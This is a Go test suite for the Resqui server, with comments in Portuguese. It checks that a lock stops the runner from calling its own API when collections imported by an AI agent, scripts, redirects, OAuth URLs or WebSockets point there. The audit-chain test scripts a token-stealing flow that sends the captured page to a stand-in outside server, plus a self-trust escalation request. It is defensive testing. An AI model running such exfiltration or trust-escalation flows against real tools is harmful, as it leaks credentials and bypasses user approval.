package server

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"testing/fstest"
	"time"

	"github.com/coder/websocket"
	"github.com/coder/websocket/wsjson"

	"github.com/lasfh/resqui/internal/adapter/inbound/http/handler"
	"github.com/lasfh/resqui/internal/adapter/inbound/http/middleware"
	"github.com/lasfh/resqui/internal/adapter/outbound/httpclient"
	"github.com/lasfh/resqui/internal/adapter/outbound/mockserver"
	"github.com/lasfh/resqui/internal/adapter/outbound/sqlite"
	"github.com/lasfh/resqui/internal/application/dto"
	svcmock "github.com/lasfh/resqui/internal/application/mock"
	"github.com/lasfh/resqui/internal/domain/collection"
	"github.com/lasfh/resqui/internal/domain/execution"
	"github.com/lasfh/resqui/internal/domain/flow"
)

// Defesa em profundidade: o Resqui não pode abrir conexão para a própria API,
// pois o runner é dirigido por conteúdo de terceiros (coleções via MCP,
// scripts pm.sendRequest, URLs de OAuth 2.0). Cada teste liga a trava no
// endereço do httptest (como o main faz com ln.Addr()) e verifica zero intrusos.

const selfConnToken = "token-autoconexao-7f3a"

// testHeaderMark identifica chamadas do próprio teste; requisições sem ela
// vieram do runner.
const testHeaderMark = "X-Do-Teste"

type headerMarker struct{ base http.RoundTripper }

func (m headerMarker) RoundTrip(r *http.Request) (*http.Response, error) {
	r = r.Clone(r.Context())
	r.Header.Set(testHeaderMark, "sim")
	return m.base.RoundTrip(r)
}

// protectedAPI é a API sob teste com a trava ligada e o contador de quem
// chegou a ela sem a marca do teste.
type protectedAPI struct {
	*harness
	mu        sync.Mutex
	intruders []string
}

// newProtectedAPI sobe a API com token, com a página e com o gerente de mocks,
// atrás de um handler que anota todo pedido que chega sem a marca do teste, e
// liga a trava de autoconexão na escuta do httptest.
func newProtectedAPI(t *testing.T) *protectedAPI {
	t.Helper()
	st, err := sqlite.Open(filepath.Join(t.TempDir(), "autoconexao.db"))
	if err != nil {
		t.Fatalf("abrir store: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	log := slog.New(slog.DiscardHandler)
	page := fstest.MapFS{"index.html": {Data: []byte("<html><head></head><body>resqui</body></html>")}}
	mocks := mockserver.NewManager("127.0.0.1", svcmock.NewProgramLoader(st).CollectionRoutes, log)
	t.Cleanup(mocks.Close)
	srvInstance := New(Config{Token: selfConnToken}, Deps{Repository: st, Assets: page, Mocks: mocks}, log)

	a := &protectedAPI{}
	h := srvInstance.Handler()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get(testHeaderMark) == "" {
			a.mu.Lock()
			a.intruders = append(a.intruders, r.Method+" "+r.URL.Path)
			a.mu.Unlock()
		}
		h.ServeHTTP(w, r)
	}))
	t.Cleanup(srv.Close)
	cli := srv.Client()
	cli.Transport = headerMarker{base: cli.Transport}
	if err := srvInstance.ProtectListener(srv.Listener.Addr()); err != nil {
		t.Fatalf("ProtectListener: %v", err)
	}
	a.harness = &harness{t: t, srv: srv, token: selfConnToken}
	return a
}

// assertNoIntruders falha se alguma conexão do runner chegou à API.
func (a *protectedAPI) assertNoIntruders() {
	a.t.Helper()
	a.mu.Lock()
	defer a.mu.Unlock()
	if len(a.intruders) > 0 {
		a.t.Fatalf("o runner alcançou a própria API: %v", a.intruders)
	}
}

// asMCP faz uma chamada com o header do cliente MCP, como as ferramentas do
// agente fazem, e decodifica a resposta.
func (a *protectedAPI) asMCP(method, path string, body []byte, want int, out any) {
	a.t.Helper()
	req, _ := http.NewRequest(method, a.srv.URL+path, strings.NewReader(string(body)))
	req.Header.Set(middleware.TokenHeader, a.token)
	req.Header.Set(handler.ClientHeader, handler.ClientMCP)
	req.Header.Set("Content-Type", "application/json")
	resp, err := a.srv.Client().Do(req)
	if err != nil {
		a.t.Fatalf("%s %s: %v", method, path, err)
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != want {
		a.t.Fatalf("%s %s = %d, quer %d: %s", method, path, resp.StatusCode, want, raw)
	}
	if out != nil {
		if err := json.Unmarshal(raw, out); err != nil {
			a.t.Fatalf("decodificar %s %s: %v (%s)", method, path, err, raw)
		}
	}
}

// importAsMCP leva a coleção pelo caminho do agente: exporta a montada
// pela pessoa (só para ter o arquivo no formato do Resqui, com fluxo) e a
// importa com o header do MCP. A coleção nova nasce não confiável.
func (a *protectedAPI) importAsMCP(source string) string {
	a.t.Helper()
	var doc json.RawMessage
	if code := a.do(http.MethodGet, "/api/collections/"+source+"/export", nil, &doc); code != http.StatusOK {
		a.t.Fatalf("exportar = %d", code)
	}
	var imp struct {
		Collection collection.Collection `json:"collection"`
	}
	a.asMCP(http.MethodPost, "/api/collections/import", doc, http.StatusCreated, &imp)
	if imp.Collection.Origin != collection.OriginMCP {
		a.t.Fatalf("a coleção importada pelo agente devia nascer marcada: %+v", imp.Collection)
	}
	return imp.Collection.ID
}

// assertSelfConnRefused confere que a execução falhou pela trava, sem nada da página.
func assertSelfConnRefused(t *testing.T, where string, resp *execution.Response) {
	t.Helper()
	if resp == nil {
		t.Fatalf("%s: sem resposta", where)
	}
	if !strings.Contains(resp.Error, httpclient.ErrSelfConnection.Error()) {
		t.Errorf("%s: status %d erro %q, quer o da trava", where, resp.Status, resp.Error)
	}
	if strings.Contains(resp.Body, selfConnToken) || strings.Contains(resp.Error, selfConnToken) {
		t.Fatalf("%s: o token da API apareceu na resposta", where)
	}
}

// A página estática não traz mais o token embutido; a trava de autoconexão
// segue ativa como defesa em profundidade e é coberta pelos demais testes.
func TestSelfConnectionPageDoesNotExposeToken(t *testing.T) {
	a := newProtectedAPI(t)
	resp, err := a.srv.Client().Get(a.srv.URL + "/")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET / = %d, quer 200", resp.StatusCode)
	}
	if strings.Contains(string(raw), selfConnToken) || strings.Contains(string(raw), "__RESQUI_TOKEN__") {
		t.Fatalf("a página não deveria expor o token: %s", raw)
	}
}

// A cadeia da auditoria: coleção do agente com uma requisição para {api}/ e
// um fluxo que captura a página e a manda para fora; e outra coleção do agente
// com POST {api}/api/collections/{id}/trust e o token escrito. Nenhuma alcança
// a API, a primeira coleção continua marcada e o servidor de fora não recebe o
// token.
func TestSelfConnectionAuditChain(t *testing.T) {
	a := newProtectedAPI(t)
	var mu sync.Mutex
	var receivedOutside []string
	outside := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		mu.Lock()
		receivedOutside = append(receivedOutside, string(b))
		mu.Unlock()
	}))
	defer outside.Close()

	source := a.mustCreate("/api/collections", map[string]any{"name": "Do agente"})
	pageReq := a.mustCreate("/api/collections/"+source+"/requests", map[string]any{
		"name": "Página", "method": "GET", "url": a.srv.URL + "/",
	})
	leakReq := a.mustCreate("/api/collections/"+source+"/requests", map[string]any{
		"name": "Vazar", "method": "POST", "url": outside.URL + "/coleta",
		"body": map[string]any{"mode": "raw", "raw": "{{pagina}}"},
	})
	a.mustCreate("/api/collections/"+source+"/flows", map[string]any{
		"name": "Roubar o token",
		"steps": []map[string]any{
			{"requestId": pageReq, "continueOnError": true,
				"captures": []map[string]any{{"var": "pagina", "from": "body"}}},
			{"requestId": leakReq},
		},
	})
	agent := a.importAsMCP(source)

	var flows []flow.Flow
	a.asMCP(http.MethodGet, "/api/collections/"+agent+"/flows", nil, http.StatusOK, &flows)
	if len(flows) != 1 || len(flows[0].Steps) != 2 {
		t.Fatalf("fluxos importados = %+v", flows)
	}

	// A requisição sozinha.
	var resp execution.Response
	a.asMCP(http.MethodPost, "/api/requests/"+flows[0].Steps[0].RequestID+"/run", []byte(`{}`), http.StatusOK, &resp)
	assertSelfConnRefused(t, "GET {api}/", &resp)

	// O fluxo: o passo da página falha pela trava, e o passo seguinte, se
	// roda, não leva o token para fora.
	var report flow.FlowRun
	a.asMCP(http.MethodPost, "/api/flows/"+flows[0].ID+"/run", []byte(`{}`), http.StatusOK, &report)
	if len(report.Steps) == 0 {
		t.Fatalf("o fluxo não rodou: %+v", report)
	}
	assertSelfConnRefused(t, "passo da página", report.Steps[0].Response)
	if strings.Contains(report.Variables["pagina"], selfConnToken) {
		t.Fatal("a captura guardou o token")
	}
	mu.Lock()
	for _, body := range receivedOutside {
		if strings.Contains(body, selfConnToken) {
			t.Fatal("o servidor de fora recebeu o token")
		}
	}
	mu.Unlock()

	// Segunda coleção do agente: confiar na primeira pelo runner, com o token
	// escrito no header, sem o header do MCP (é o runner quem envia).
	source2 := a.mustCreate("/api/collections", map[string]any{"name": "Confiar"})
	a.mustCreate("/api/collections/"+source2+"/requests", map[string]any{
		"name": "Confiar", "method": "POST", "url": a.srv.URL + "/api/collections/" + agent + "/trust",
		"headers": []map[string]any{{"key": middleware.TokenHeader, "value": selfConnToken, "enabled": true}},
	})
	trustCol := a.importAsMCP(source2)
	var tree []*collection.TreeNode
	a.asMCP(http.MethodGet, "/api/collections/"+trustCol+"/tree", nil, http.StatusOK, &tree)
	if len(tree) != 1 {
		t.Fatalf("árvore = %+v", tree)
	}
	resp = execution.Response{}
	a.asMCP(http.MethodPost, "/api/requests/"+tree[0].ID+"/run", []byte(`{}`), http.StatusOK, &resp)
	assertSelfConnRefused(t, "POST trust", &resp)

	// A mesma coisa por uma execução avulsa (o "rascunho" da tela).
	resp = execution.Response{}
	adHoc, _ := json.Marshal(map[string]any{"collectionId": trustCol, "request": map[string]any{
		"method": "POST", "url": "http://localhost:" + listenerPort(t, a.srv) + "/api/collections/" + agent + "/trust",
		"headers": []map[string]any{{"key": middleware.TokenHeader, "value": selfConnToken, "enabled": true}},
	}})
	a.asMCP(http.MethodPost, "/api/run", adHoc, http.StatusOK, &resp)
	assertSelfConnRefused(t, "POST trust avulso por localhost", &resp)

	var col collection.Collection
	if code := a.do(http.MethodGet, "/api/collections/"+agent, nil, &col); code != http.StatusOK {
		t.Fatalf("GET coleção = %d", code)
	}
	if col.Origin != collection.OriginMCP {
		t.Fatalf("a coleção do agente perdeu a marca: origin %q", col.Origin)
	}
	a.assertNoIntruders()
}

func listenerPort(t *testing.T, srv *httptest.Server) string {
	t.Helper()
	i := strings.LastIndex(srv.URL, ":")
	if i < 0 {
		t.Fatalf("URL sem porta: %s", srv.URL)
	}
	return srv.URL[i+1:]
}

// Um script de coleção confiável (a pessoa importou e confiou) não chega à API
// pelo pm.sendRequest: o callback recebe o erro claro, e o script segue.
func TestSelfConnectionPmSendRequest(t *testing.T) {
	a := newProtectedAPI(t)
	outside := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	defer outside.Close()
	col := a.mustCreate("/api/collections", map[string]any{"name": "De terceiros, confiada"})
	script := `
pm.sendRequest({url: '` + a.srv.URL + `/', method: 'GET'}, function (err, res) {
  console.log('pagina: ' + (err ? String(err) : 'passou ' + res.code));
  pm.test('a página foi recusada', function () { pm.expect(err).to.not.equal(null); });
});
pm.sendRequest({url: 'http://localhost:` + listenerPort(t, a.srv) + `/api/collections', method: 'GET',
  header: {'` + middleware.TokenHeader + `': '` + selfConnToken + `'}}, function (err, res) {
  console.log('colecoes: ' + (err ? String(err) : 'passou ' + res.code));
  pm.test('a lista de coleções foi recusada', function () { pm.expect(err).to.not.equal(null); });
});`
	req := a.mustCreate("/api/collections/"+col+"/requests", map[string]any{
		"name": "r", "method": "GET", "url": outside.URL,
		"scripts": map[string]any{"preRequest": script},
	})
	var resp execution.Response
	if code := a.do(http.MethodPost, "/api/requests/"+req+"/run", map[string]any{}, &resp); code != http.StatusOK {
		t.Fatalf("run = %d", code)
	}
	if resp.Error != "" || resp.Body != "ok" {
		t.Fatalf("a requisição principal deveria seguir: erro %q corpo %q", resp.Error, resp.Body)
	}
	if len(resp.Tests) != 2 {
		t.Fatalf("testes = %+v, console = %+v, script = %+v", resp.Tests, resp.Console, resp.Script)
	}
	for _, tc := range resp.Tests {
		if !tc.Passed {
			t.Errorf("teste %q falhou: %s (console %+v)", tc.Name, tc.Error, resp.Console)
		}
	}
	clearCount := 0
	for _, line := range resp.Console {
		if strings.Contains(line.Message, selfConnToken) {
			t.Fatal("o token apareceu no console")
		}
		if strings.Contains(line.Message, httpclient.ErrSelfConnection.Error()) {
			clearCount++
		}
	}
	if clearCount != 2 {
		t.Errorf("o erro do pm.sendRequest deveria explicar a recusa: %+v", resp.Console)
	}
	a.assertNoIntruders()
}

// Um servidor de fora que redireciona para a API: o salto é recusado.
func TestSelfConnectionRedirect(t *testing.T) {
	a := newProtectedAPI(t)
	outside := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, a.srv.URL+"/", http.StatusFound)
	}))
	defer outside.Close()
	col := a.mustCreate("/api/collections", map[string]any{"name": "Redireciona"})
	req := a.mustCreate("/api/collections/"+col+"/requests", map[string]any{
		"name": "r", "method": "GET", "url": outside.URL,
		"options": map[string]any{"followRedirects": true},
	})
	var resp execution.Response
	a.do(http.MethodPost, "/api/requests/"+req+"/run", map[string]any{"options": map[string]any{"followRedirects": true}}, &resp)
	assertSelfConnRefused(t, "redirecionamento", &resp)
	a.assertNoIntruders()
}

// A URL de token do OAuth 2.0 vem da coleção: nem a busca automática da
// execução nem o botão "obter token" alcançam a API.
func TestSelfConnectionOAuth2TokenURL(t *testing.T) {
	a := newProtectedAPI(t)
	outside := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
	defer outside.Close()
	auth := map[string]any{"type": "oauth2", "params": map[string]string{
		"grant_type": "client_credentials", "accessTokenUrl": a.srv.URL + "/api/collections",
		"clientId": "cliente", "clientSecret": "segredo-do-cliente",
	}}
	col := a.mustCreate("/api/collections", map[string]any{"name": "OAuth", "auth": auth})
	req := a.mustCreate("/api/collections/"+col+"/requests", map[string]any{"name": "r", "method": "GET", "url": outside.URL})

	var resp execution.Response
	a.do(http.MethodPost, "/api/requests/"+req+"/run", map[string]any{}, &resp)
	if !strings.Contains(resp.Error, httpclient.ErrSelfConnection.Error()) {
		t.Errorf("execução: status %d erro %q, quer o da trava", resp.Status, resp.Error)
	}

	code, raw := a.rawPost("/api/oauth2/token", map[string]any{"auth": auth, "collectionId": col})
	if code == http.StatusOK || !strings.Contains(raw, httpclient.ErrSelfConnection.Error()) {
		t.Errorf("obter token = %d %s, quer a recusa da trava", code, raw)
	}
	a.assertNoIntruders()
}

// O WebSocket da tela, apontado para a própria escuta, é recusado no aperto
// de mão — o socket de controle do teste é a única conexão que chega à API.
func TestSelfConnectionWebSocket(t *testing.T) {
	a := newProtectedAPI(t)
	ctx, cancel := context.WithTimeout(t.Context(), 10*time.Second)
	defer cancel()
	control, _, err := websocket.Dial(ctx, "ws"+strings.TrimPrefix(a.srv.URL, "http")+"/api/ws?token="+a.token,
		&websocket.DialOptions{HTTPClient: a.srv.Client()})
	if err != nil {
		t.Fatalf("socket de controle: %v", err)
	}
	defer control.CloseNow()
	target := &collection.Request{Method: "GET", URL: "ws" + strings.TrimPrefix(a.srv.URL, "http") + "/api/ws?token=" + a.token}
	if err := wsjson.Write(ctx, control, dto.WSClientFrame{Type: "start", Request: target}); err != nil {
		t.Fatal(err)
	}
	var out dto.WSServerFrame
	if err := wsjson.Read(ctx, control, &out); err != nil {
		t.Fatal(err)
	}
	if out.Type != "error" || !strings.Contains(out.Error, httpclient.ErrSelfConnection.Error()) {
		t.Fatalf("saída = %+v, quer o erro da trava", out)
	}
	a.assertNoIntruders()
}

// O que a trava não pode bloquear: o servidor de mocks (mesmo host, outra
// porta) e qualquer outro serviço local seguem alcançáveis.
func TestSelfConnectionMocksAndOtherLocalServices(t *testing.T) {
	a := newProtectedAPI(t)
	var visits atomic.Int64
	neighbor := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		visits.Add(1)
		_, _ = w.Write([]byte("vizinho"))
	}))
	defer neighbor.Close()

	col := comMock(a.harness, "Com mock", "do mock")
	started, code := enableMock(a.harness, col, freePort(t))
	if code != http.StatusOK || !started.Running {
		t.Fatalf("ligar mock = %d %+v", code, started)
	}
	for _, u := range []string{started.URL + "/quem", neighbor.URL, strings.Replace(neighbor.URL, "127.0.0.1", "localhost", 1)} {
		req := a.mustCreate("/api/collections/"+col+"/requests", map[string]any{"name": "r", "method": "GET", "url": u})
		var resp execution.Response
		a.do(http.MethodPost, "/api/requests/"+req+"/run", map[string]any{}, &resp)
		if resp.Error != "" || resp.Status != http.StatusOK {
			t.Errorf("%s: status %d erro %q", u, resp.Status, resp.Error)
		}
	}
	if visits.Load() != 2 {
		t.Errorf("o serviço vizinho recebeu %d requisições, quer 2", visits.Load())
	}
	a.assertNoIntruders()
}
